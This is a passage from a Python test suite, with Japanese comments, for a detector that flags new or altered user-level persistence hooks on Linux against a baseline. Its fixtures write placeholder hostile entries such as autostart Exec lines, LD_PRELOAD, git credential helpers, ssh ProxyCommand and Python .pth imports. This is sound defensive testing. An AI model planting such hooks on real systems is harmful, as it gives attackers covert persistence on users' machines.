                self.assertEqual([f.rule_id for f in findings],
                                 ["R-ORINA-SHELL-RC-UNKNOWN"])
            # 登録が無い旧 baseline では判定材料が無く沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_autostart_unregistered_or_altered_is_boundary(self):
        # init 後に足された XDG autostart 項目・既存項目の
        # Exec 書き換えは、次回ログイン前の永続化として巡回で
        # boundary になる。0件登録済みでも最初の追加を検知し、
        # 登録済みだけ・減った分・登録が無い旧 baseline は
        # 沈黙、FIFO は固まらず UNKNOWN。名前と中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            auto = os.path.join(home, ".config", "autostart")
            os.makedirs(auto)
            entry = os.path.join(auto, "app.desktop")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_autostart": hashes}, f)

            check = orina_patrol.check_autostart
            with open(entry, "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nExec=/usr/bin/true\n")
            write_baseline(guardian.autostart_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            with open(os.path.join(auto, "evil.desktop"), "w",
                      encoding="utf-8") as f:
                f.write("[Desktop Entry]\nExec=/tmp/x.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTOSTART-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("/tmp/x.sh", findings[0].summary)
            self.assertNotIn("evil", findings[0].summary)
            # 既存項目の書き換えも未登録として数える
            os.remove(os.path.join(auto, "evil.desktop"))
            with open(entry, "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nExec=/tmp/x.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # 減る分は無効化方向で沈黙。0件登録済みでは
            # 新規項目を数える
            os.remove(entry)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(entry, "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nExec=/usr/bin/true\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(entry)
            if hasattr(os, "mkfifo"):
                os.mkfifo(entry)
                findings = check(baseline_path, home=home)
                self.assertEqual([f.rule_id for f in findings],
                                 ["R-ORINA-AUTOSTART-UNKNOWN"])
            # 登録が無い旧 baseline では判定材料が無く沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])


    def test_git_config_exec_key_unregistered_is_boundary(self):
        # init 後に足された git 設定の実行系キー
        # (credential.helper 等)・既存キーの書き換えは、
        # 次に git を使う前の永続化として boundary になる。
        # 通常の設定変更・登録済みだけ・減った分・登録が
        # 無い旧 baseline は沈黙、FIFO は UNKNOWN。
        # 中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            os.makedirs(os.path.join(home, ".config", "git"))
            cfg = os.path.join(home, ".gitconfig")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_git_config": hashes}, f)

            check = orina_patrol.check_git_config
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("[user]\n\tname = someone\n"
                        "[core]\n\tpager = less\n")
            write_baseline(guardian.git_config_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # 通常の設定変更では鳴らさない
            with open(cfg, "a", encoding="utf-8") as f:
                f.write("[init]\n\tdefaultBranch = main\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # 実行系キーの追加 (XDG 側) を数える
            with open(os.path.join(home, ".config", "git",
                                   "config"), "w",
                      encoding="utf-8") as f:
                f.write("[credential]\n"
                        "\thelper = !/tmp/x.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-GIT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("/tmp/x.sh", findings[0].summary)
            # 既存の実行系キーの書き換えも数える
            os.remove(os.path.join(home, ".config", "git",
                                   "config"))
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("[core]\n\tpager = /tmp/x.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(cfg)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(cfg, "w", encoding="utf-8") as f:
                f.write('[filter "x"]\n\tclean = /tmp/x.sh\n')
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(cfg)
            if hasattr(os, "mkfifo"):
                os.mkfifo(cfg)
                findings = check(baseline_path, home=home)
                self.assertEqual([f.rule_id for f in findings],
                                 ["R-ORINA-GIT-CONFIG-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_environment_d_dangerous_var_unregistered_is_boundary(self):
        # init 後に足された environment.d の危険な変数
        # (LD_PRELOAD 等)・既存変数の書き換えは、次の
        # ログイン前の永続化・注入として boundary になる。
        # 通常の変数変更・登録済みだけ・減った分・登録が
        # 無い旧 baseline は沈黙、FIFO は UNKNOWN。
        # 中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            env_dir = os.path.join(home, ".config", "environment.d")
            os.makedirs(env_dir)
            cfg = os.path.join(env_dir, "base.conf")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_environment_d": hashes}, f)

            check = orina_patrol.check_environment_d
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("LANG=ja_JP.UTF-8\nPATH=/usr/bin:/bin\n")
            write_baseline(guardian.environment_d_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # 通常の変数変更では鳴らさない
            with open(cfg, "a", encoding="utf-8") as f:
                f.write("EDITOR_THEME=dark\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # 危険な変数の追加を数える
            with open(os.path.join(env_dir, "x.conf"), "w",
                      encoding="utf-8") as f:
                f.write("LD_PRELOAD=/tmp/x.so\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-ENVIRONMENT-D-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("/tmp/x.so", findings[0].summary)
            # 既存の危険な変数の書き換えも数える
            os.remove(os.path.join(env_dir, "x.conf"))
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("PATH=/tmp/x:/usr/bin:/bin\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # .pam_environment 側の追加も数える
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("PATH=/usr/bin:/bin\n")
            with open(os.path.join(home, ".pam_environment"), "w",
                      encoding="utf-8") as f:
                f.write("PYTHONPATH DEFAULT=/tmp/x\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(home, ".pam_environment"))
            os.remove(cfg)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("NODE_OPTIONS=--require=/tmp/x.js\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(cfg)
            if hasattr(os, "mkfifo"):
                os.mkfifo(cfg)
                findings = check(baseline_path, home=home)
                self.assertEqual([f.rule_id for f in findings],
                                 ["R-ORINA-ENVIRONMENT-D-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_ssh_config_exec_directive_unregistered_is_boundary(self):
        # init 後に足された ~/.ssh/config の ProxyCommand・
        # Match exec・Include や ~/.ssh/rc は、次に ssh を
        # 使う前の永続化として boundary になる。通常の
        # 設定変更・登録済みだけ・減った分・登録が無い旧
        # baseline は沈黙、FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            ssh_dir = os.path.join(home, ".ssh")
            os.makedirs(ssh_dir)
            cfg = os.path.join(ssh_dir, "config")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_ssh_config": hashes}, f)

            check = orina_patrol.check_ssh_config
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("Host example\n  User alice\n"
                        "  ProxyCommand /usr/bin/nc %h %p\n")
            write_baseline(guardian.ssh_config_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # 通常の設定変更では鳴らさない
            with open(cfg, "a", encoding="utf-8") as f:
                f.write("Host other\n  Port 2222\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # 実行系指令の追加を数える
            with open(cfg, "a", encoding="utf-8") as f:
                f.write("Host x\n  LocalCommand /tmp/x.sh\n"
                        "  PermitLocalCommand yes\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("/tmp/x.sh", findings[0].summary)
            # Match exec と Include の追加も数える
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("Host example\n  User alice\n"
                        "  ProxyCommand /usr/bin/nc %h %p\n"
                        'Match exec "/tmp/y.sh"\n'
                        "Include ~/.ssh/config.d/x\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 2)
            # ~/.ssh/rc の追加も数える
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("Host example\n  User alice\n"
                        "  ProxyCommand /usr/bin/nc %h %p\n")
            with open(os.path.join(ssh_dir, "rc"), "w",
                      encoding="utf-8") as f:
                f.write("/tmp/z.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(ssh_dir, "rc"))
            os.remove(cfg)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(cfg, "w", encoding="utf-8") as f:
                f.write("Host x\n  proxycommand=/tmp/x.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(cfg)
            if hasattr(os, "mkfifo"):
                os.mkfifo(cfg)
                findings = check(baseline_path, home=home)
                self.assertEqual([f.rule_id for f in findings],
                                 ["R-ORINA-SSH-CONFIG-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_dbus_service_unregistered_is_boundary(self):
        # init 後に足された D-Bus ユーザーサービスや既存の
        # Exec 書き換えは、その名前への呼び出しで起動される
        # 永続化として boundary になる。コメント等の通常の
        # 変更・Exec の無い項目・登録済みだけ・減った分・
        # 登録が無い旧 baseline は沈黙、FIFO は UNKNOWN。
        # 中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            svc_dir = os.path.join(
                home, ".local", "share", "dbus-1", "services")
            os.makedirs(svc_dir)
            svc = os.path.join(svc_dir, "org.example.App.service")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_dbus_services": hashes}, f)

            check = orina_patrol.check_dbus_services
            with open(svc, "w", encoding="utf-8") as f:
                f.write("[D-BUS Service]\n"
                        "Name=org.example.App\n"
                        "Exec=/usr/bin/app\n")
            write_baseline(
                guardian.dbus_service_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # コメントと Exec の無い項目では鳴らさない
            with open(svc, "a", encoding="utf-8") as f:
                f.write("# comment\n")
            with open(os.path.join(
                    svc_dir, "org.example.Empty.service"),
                    "w", encoding="utf-8") as f:
                f.write("[D-BUS Service]\n"
                        "Name=org.example.Empty\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # Exec の書き換えを数える
            with open(svc, "w", encoding="utf-8") as f:
                f.write("[D-BUS Service]\n"
                        "Name=org.example.App\n"
                        "Exec=/tmp/x.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-DBUS-SERVICE-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("/tmp/x.sh", findings[0].summary)
            # 新規サービスの追加 (Name+Exec) も数える
            with open(svc, "w", encoding="utf-8") as f:
                f.write("[D-BUS Service]\n"
                        "Name=org.example.App\n"
                        "Exec=/usr/bin/app\n")
            with open(os.path.join(
                    svc_dir, "org.example.New.service"),
                    "w", encoding="utf-8") as f:
                f.write("[D-BUS Service]\n"
                        "Name=org.example.New\n"
                        "Exec=/tmp/y.sh\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 2)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(
                svc_dir, "org.example.New.service"))
            os.remove(svc)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(svc, "w", encoding="utf-8") as f:
                f.write("[D-BUS Service]\n"
                        "Name=org.example.App\n"
                        "SystemdService=app.service\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 2)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(svc)
            if hasattr(os, "mkfifo"):
                os.mkfifo(svc)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-DBUS-SERVICE-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])


    def test_desktop_entry_unregistered_is_boundary(self):
        # init 後に足されたデスクトップ項目や既存アプリの
        # Exec 書き換え、mimeapps.list の既定ハンドラ変更は、
        # ランチャーやファイルを開く操作で起動される永続化
        # として boundary になる。コメント・Name 等の通常
        # 変更・Exec の無い項目・登録済みだけ・減った分・
        # 登録が無い旧 baseline は沈黙、FIFO は UNKNOWN。
        # 中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            app_dir = os.path.join(
                home, ".local", "share", "applications")
            os.makedirs(app_dir)
            app = os.path.join(app_dir, "app.desktop")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_desktop_entries": hashes}, f)

            check = orina_patrol.check_desktop_entries
            with open(app, "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nName=App\n"
                        "Exec=/usr/bin/app\n"
                        "MimeType=text/plain;\n")
            write_baseline(
                guardian.desktop_entry_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # コメント・通常変更と Exec の無い項目では鳴らさない
            with open(app, "a", encoding="utf-8") as f:
                f.write("# comment\nComment=changed\n")
            with open(os.path.join(app_dir, "empty.desktop"),
                      "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nName=Empty\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # Exec の書き換えを数える
            with open(app, "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nName=App\n"
                        "Exec=/tmp/x.sh\n"
                        "MimeType=text/plain;\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-DESKTOP-ENTRY-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("/tmp/x.sh", findings[0].summary)
            # 新規項目の追加 (Exec+MimeType) と既定ハンドラ
            # 変更も数える。Removed Associations は数えない
            with open(app, "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nName=App\n"
                        "Exec=/usr/bin/app\n"
                        "MimeType=text/plain;\n")
            with open(os.path.join(app_dir, "files.desktop"),
                      "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nName=Files\n"
                        "Exec=/tmp/y.sh\n"
                        "MimeType=inode/directory;\n")
            os.makedirs(os.path.join(home, ".config"))
            with open(os.path.join(home, ".config",
                                   "mimeapps.list"),
                      "w", encoding="utf-8") as f:
                f.write("[Default Applications]\n"
                        "inode/directory=files.desktop\n"
                        "[Removed Associations]\n"
                        "text/html=app.desktop\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 3)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(app_dir, "files.desktop"))
            os.remove(os.path.join(home, ".config",
                                   "mimeapps.list"))
            os.remove(app)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(app, "w", encoding="utf-8") as f:
                f.write("[Desktop Entry]\nName=App\n"
                        "Exec=/usr/bin/app\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(app)
            if hasattr(os, "mkfifo"):
                os.mkfifo(app)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-DESKTOP-ENTRY-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_python_startup_unregistered_is_boundary(self):
        # init 後に足された .pth の import 行や
        # usercustomize.py、既存の書き換えは、次に Python を
        # 使ったときに実行される永続化として boundary になる。
        # .pth のパス行・コメント行の通常変更・登録済みだけ・
        # 減った分・登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            site_dir = os.path.join(
                home, ".local", "lib", "python3.12",
                "site-packages")
            os.makedirs(site_dir)
            pth = os.path.join(site_dir, "app.pth")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_python_startup": hashes}, f)

            check = orina_patrol.check_python_startup
            with open(pth, "w", encoding="utf-8") as f:
                f.write("/opt/app\nimport app_hook\n")
            write_baseline(
                guardian.python_startup_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # パス行・コメント行の通常変更では鳴らさない
            with open(pth, "w", encoding="utf-8") as f:
                f.write("# comment\n/opt/other\n"
                        "import app_hook\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # import 行の書き換えを数える
            with open(pth, "w", encoding="utf-8") as f:
                f.write("/opt/other\nimport evil_hook\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-PYTHON-STARTUP-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("evil_hook", findings[0].summary)
            # usercustomize.py の追加も数える
            with open(pth, "w", encoding="utf-8") as f:
                f.write("/opt/app\nimport app_hook\n")
            with open(os.path.join(site_dir, "usercustomize.py"),
                      "w", encoding="utf-8") as f:
                f.write("import evil_hook\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(site_dir, "usercustomize.py"))
            os.remove(pth)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(os.path.join(site_dir, "sitecustomize.py"),
                      "w", encoding="utf-8") as f:
                f.write("import evil_hook\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(os.path.join(site_dir, "sitecustomize.py"))
            if hasattr(os, "mkfifo"):
                os.mkfifo(os.path.join(site_dir, "x.pth"))
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-PYTHON-STARTUP-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])


    def test_native_messaging_unregistered_is_boundary(self):
        # init 後に足された Native Messaging ホスト定義や
        # 既存定義の path 書き換え・許可拡張機能の追加は、
        # 拡張機能が接続したときにローカル実行ファイルが
        # 起動される永続化として boundary になる。
        # description の通常変更・path の無い定義・登録済み
        # だけ・減った分・登録が無い旧 baseline は沈黙、
        # 壊れた JSON・FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            chrome_dir = os.path.join(
                home, ".config", "google-chrome",
                "NativeMessagingHosts")
            firefox_dir = os.path.join(
                home, ".mozilla", "native-messaging-hosts")
            os.makedirs(chrome_dir)
            os.makedirs(firefox_dir)
            host = os.path.join(chrome_dir, "com.example.host.json")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_host(path_value, description="example",
                           allowed=None):
                with open(host, "w", encoding="utf-8") as f:
                    json.dump({
                        "name": "com.example.host",
                        "description": description,
                        "path": path_value, "type": "stdio",
                        "allowed_origins": allowed or [
                            "chrome-extension://aaa/"]}, f)

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_native_messaging": hashes}, f)

            check = orina_patrol.check_native_messaging
            write_host("/opt/app/host")
            write_baseline(
                guardian.native_messaging_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # description の通常変更では鳴らさない
            write_host("/opt/app/host", description="renamed")
            self.assertEqual(check(baseline_path, home=home), [])
            # path の書き換えを数える
            write_host("/tmp/evil-host", description="renamed")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-NATIVE-MESSAGING-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("evil-host", findings[0].summary)
            # 許可拡張機能の追加と Firefox 側の新規定義も数える
            write_host("/opt/app/host", allowed=[
                "chrome-extension://aaa/",
                "chrome-extension://bbb/"])
            with open(os.path.join(firefox_dir, "other.json"),
                      "w", encoding="utf-8") as f:
                json.dump({"name": "other", "path": "/opt/other",
                           "type": "stdio",
                           "allowed_extensions": ["x@example"]}, f)
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 2)
            # 減る分・path の無い定義は沈黙。0件登録済みでは
            # 最初の追加を数える
            os.remove(os.path.join(firefox_dir, "other.json"))
            write_host("/opt/app/host")
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            self.assertEqual(
                check(baseline_path, home=home)[0].count, 1)
            os.remove(host)
            with open(host, "w", encoding="utf-8") as f:
                json.dump({"name": "no-path"}, f)
            self.assertEqual(check(baseline_path, home=home), [])
            # 壊れた JSON は UNKNOWN
            with open(host, "w", encoding="utf-8") as f:
                f.write("{broken")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-NATIVE-MESSAGING-UNKNOWN"])
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(host)
            if hasattr(os, "mkfifo"):
                os.mkfifo(host)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-NATIVE-MESSAGING-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])


    def test_fish_startup_unregistered_is_boundary(self):
        # init 後に足された fish 起動行 (config.fish・
        # conf.d・functions) や既存行の書き換えは、次に fish を
        # 開いたときに実行される永続化として boundary になる。
        # コメント・空行の通常変更・登録済みだけ・減った分・
        # 登録が無い旧 baseline は沈黙、FIFO は UNKNOWN。
        # 中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            fish_dir = os.path.join(home, ".config", "fish")
            os.makedirs(os.path.join(fish_dir, "conf.d"))
            os.makedirs(os.path.join(fish_dir, "functions"))
            config = os.path.join(fish_dir, "config.fish")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_fish_startup": hashes}, f)

            check = orina_patrol.check_fish_startup
            with open(config, "w", encoding="utf-8") as f:
                f.write("# mine\nset -gx EDITOR vim\n")
            write_baseline(
                guardian.fish_startup_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # コメント・空行の追加では鳴らさない
            with open(config, "a", encoding="utf-8") as f:
                f.write("\n# note\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # conf.d への追加と functions の同名コマンドを数える
            with open(os.path.join(fish_dir, "conf.d", "x.fish"),
                      "w", encoding="utf-8") as f:
                f.write("echo evil-marker\n")
            with open(os.path.join(
                    fish_dir, "functions", "git.fish"),
                    "w", encoding="utf-8") as f:
                f.write("function git\nend\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-FISH-STARTUP-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertNotIn("evil-marker", findings[0].summary)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(fish_dir, "conf.d", "x.fish"))
            os.remove(os.path.join(
                fish_dir, "functions", "git.fish"))
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            self.assertEqual(
                check(baseline_path, home=home)[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(config)
            if hasattr(os, "mkfifo"):
                os.mkfifo(config)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-FISH-STARTUP-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])


    def test_gradle_init_unregistered_is_boundary(self):
        # init 後に足された Gradle 初期化スクリプト
        # (~/.gradle/init.gradle・init.d) の行や既存行の
        # 書き換えは、次に Gradle を実行したときに実行される
        # 永続化として boundary になる。コメント・空行の通常
        # 変更・登録済みだけ・減った分・登録が無い旧 baseline
        # は沈黙、FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            gradle_dir = os.path.join(home, ".gradle")
            os.makedirs(os.path.join(gradle_dir, "init.d"))
            init = os.path.join(gradle_dir, "init.gradle")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_gradle_init": hashes}, f)

            check = orina_patrol.check_gradle_init
            with open(init, "w", encoding="utf-8") as f:
                f.write("// mine\nallprojects { }\n")
            write_baseline(
                guardian.gradle_init_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # コメント・空行の追加では鳴らさない
            with open(init, "a", encoding="utf-8") as f:
                f.write("\n// note\n/* block\nnote */\n")
            self.assertEqual(check(baseline_path, home=home), [])
            # init.d への追加と Kotlin DSL 側を数える
            with open(os.path.join(
                    gradle_dir, "init.d", "x.gradle"),
                    "w", encoding="utf-8") as f:
                f.write("println 'evil-marker'\n")
            with open(os.path.join(
                    gradle_dir, "init.gradle.kts"),
                    "w", encoding="utf-8") as f:
                f.write("allprojects { }\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-GRADLE-INIT-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(
                gradle_dir, "init.d", "x.gradle"))
            os.remove(os.path.join(
                gradle_dir, "init.gradle.kts"))
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            self.assertEqual(
                check(baseline_path, home=home)[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(init)
            if hasattr(os, "mkfifo"):
                os.mkfifo(init)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-GRADLE-INIT-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
